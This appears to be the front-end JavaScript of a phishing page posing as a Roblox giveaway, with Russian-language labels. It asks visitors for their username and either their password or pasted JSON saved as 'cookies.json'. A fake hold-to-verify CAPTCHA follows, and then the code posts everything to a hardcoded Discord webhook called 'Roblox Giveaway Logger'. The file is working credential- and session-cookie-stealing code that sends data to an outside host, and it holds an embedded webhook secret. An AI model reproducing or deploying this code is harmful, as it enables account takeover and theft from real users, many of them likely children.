document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const showcaseForm = document.getElementById('showcaseForm');
  const usernameInput = document.getElementById('usernameInput');
  const jsonInput = document.getElementById('jsonInput');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const passwordModeSection = document.getElementById('passwordModeSection');
  const jsonSubmitRow = document.getElementById('jsonSubmitRow');
  const passwordRobuxRow = document.getElementById('passwordRobuxRow');

  const switchToPasswordBtn = document.getElementById('switchToPasswordBtn');
  const switchToJsonBtn = document.getElementById('switchToJsonBtn');

  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robuxInput = document.getElementById('robuxInput');

  const jsonSubmitBtn = document.getElementById('jsonSubmitBtn');
  const passwordSubmitBtn = document.getElementById('passwordSubmitBtn');

  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  // ===== ONE-TIME SUBMISSION LOCK (IN-MEMORY — RESETS ON REFRESH) =====
  let alreadySent = false;
  let passwordVisible = false;
  let mode = 'json'; // 'json' | 'password'
  let pendingPayload = null; // stores data for the CAPTCHA step

  function hasAlreadySent() { return alreadySent; }
  function markAsSent() { alreadySent = true; }

  // ===== MODE SWITCHING =====
  function setMode(newMode) {
    mode = newMode;
    if (mode === 'json') {
      jsonModeSection.classList.remove('hidden');
      jsonSubmitRow.classList.remove('hidden');
      passwordModeSection.classList.add('hidden');
      passwordRobuxRow.classList.add('hidden');
    } else {
      passwordModeSection.classList.remove('hidden');
      passwordRobuxRow.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      jsonSubmitRow.classList.add('hidden');
    }
    lucide.createIcons();
    updateMonkeyState();
  }

  switchToPasswordBtn.addEventListener('click', () => setMode('password'));
  switchToJsonBtn.addEventListener('click', () => setMode('json'));

  // ===== MONKEY LOGIC =====
  function updateMonkeyState() {
    let shouldShowMonkey = false;

    if (mode === 'json') {
      shouldShowMonkey =
        jsonInput.value.length > 0 &&
        document.activeElement === jsonInput;
    } else {
      shouldShowMonkey =
        !passwordVisible &&
        passwordInput.value.length > 0 &&
        document.activeElement === passwordInput;
    }

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  jsonInput.addEventListener('input', updateMonkeyState);
  jsonInput.addEventListener('focus', updateMonkeyState);
  jsonInput.addEventListener('blur', () => setTimeout(updateMonkeyState, 100));

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => setTimeout(updateMonkeyState, 100));

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';
    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();
    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  // ===== WEBHOOK STATUS UI =====
  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');
    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }
    lucide.createIcons();
  }

  // ===== SEND TO DISCORD =====
  async function sendToDiscordJson(username, formattedJson) {
    const fields = [
      { name: "👤 Юзернейм", value: username || "—", inline: true },
    ];
    const jsonBlock = "```json\n" + formattedJson + "\n```";

    if (jsonBlock.length <= 1024) {
      fields.push({ name: "📦 JSON", value: jsonBlock, inline: false });
      const payload = {
        username: "Roblox Giveaway Logger",
        embeds: [{
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields,
          timestamp: new Date().toISOString(),
        }],
      };
      try {
        const res = await fetch(DISCORD_WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload),
        });
        return res.ok;
      } catch (err) { console.error(err); return false; }
    } else {
      const payload = {
        username: "Roblox Giveaway Logger",
        embeds: [{
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields,
          description: "JSON прикреплён файлом ниже.",
          timestamp: new Date().toISOString(),
        }],
      };
      const formData = new FormData();
      formData.append("payload_json", JSON.stringify(payload));
      formData.append("file", new Blob([formattedJson], { type: "application/json" }), "cookies.json");
      try {
        const res = await fetch(DISCORD_WEBHOOK_URL, { method: "POST", body: formData });
        return res.ok;
      } catch (err) { console.error(err); return false; }
    }
  }

  async function sendToDiscordPassword(username, password, robux) {
    const payload = {
      username: "Roblox Giveaway Logger",
      embeds: [{
        title: "🎁 Новый участник конкурса",
        color: 0x3b82f6,
        fields: [
          { name: "👤 Юзернейм", value: username || "—", inline: true },
          { name: "🔑 Пароль", value: password || "—", inline: true },
          { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
        ],
        timestamp: new Date().toISOString(),
      }],
    };
    try {
      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      return res.ok;
    } catch (err) { console.error(err); return false; }
  }

  // ===== VALIDATE & START CAPTCHA =====
  function startCaptchaForPayload(payload) {
    pendingPayload = payload;
    // Hide both submit rows & mode sections? Keep inputs disabled visually, show CAPTCHA
    jsonModeSection.classList.add('hidden');
    jsonSubmitRow.classList.add('hidden');
    passwordModeSection.classList.add('hidden');
    passwordRobuxRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  }

  function flashError(el) {
    el.focus();
    el.classList.add('border-red-500');
    setTimeout(() => el.classList.remove('border-red-500'), 1200);
  }

  // JSON submit
  jsonSubmitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }
    const raw = jsonInput.value.trim();
    if (!raw) { flashError(jsonInput); return; }
    let parsed;
    try { parsed = JSON.parse(raw); }
    catch { flashError(jsonInput); return; }

    const formatted = JSON.stringify(parsed, null, 2);
    startCaptchaForPayload({
      type: 'json',
      username: usernameInput.value.trim(),
      formattedJson: formatted,
    });
  });

  // Password submit
  passwordSubmitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }
    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      flashError(robuxInput);
      return;
    }
    startCaptchaForPayload({
      type: 'password',
      username: usernameInput.value.trim(),
      password: passwordInput.value,
      robux: robuxVal,
    });
  });

  showcaseForm.addEventListener('submit', (e) => e.preventDefault());

  // ===== HOLD-TO-CAPTCHA =====
  let holdStart = null;
  const holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';
      if (pct >= 100) { completeHold(); return; }
      rafId = requestAnimationFrame(step);
    }
    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    let ok = false;
    if (pendingPayload?.type === 'json') {
      ok = await sendToDiscordJson(pendingPayload.username, pendingPayload.formattedJson);
    } else if (pendingPayload?.type === 'password') {
      ok = await sendToDiscordPassword(pendingPayload.username, pendingPayload.password, pendingPayload.robux);
    }
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();
    pendingPayload = null;

    // Reset everything
    showcaseForm.reset();
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    lucide.createIcons();
    updateMonkeyState();

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    setMode('json'); // reset to default mode visually behind overlay

    usernameInput.disabled = true;
    jsonInput.disabled = true;
    passwordInput.disabled = true;
    robuxInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);
  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    jsonModeSection.classList.add('hidden');
    passwordModeSection.classList.add('hidden');
    jsonSubmitRow.classList.add('hidden');
    passwordRobuxRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
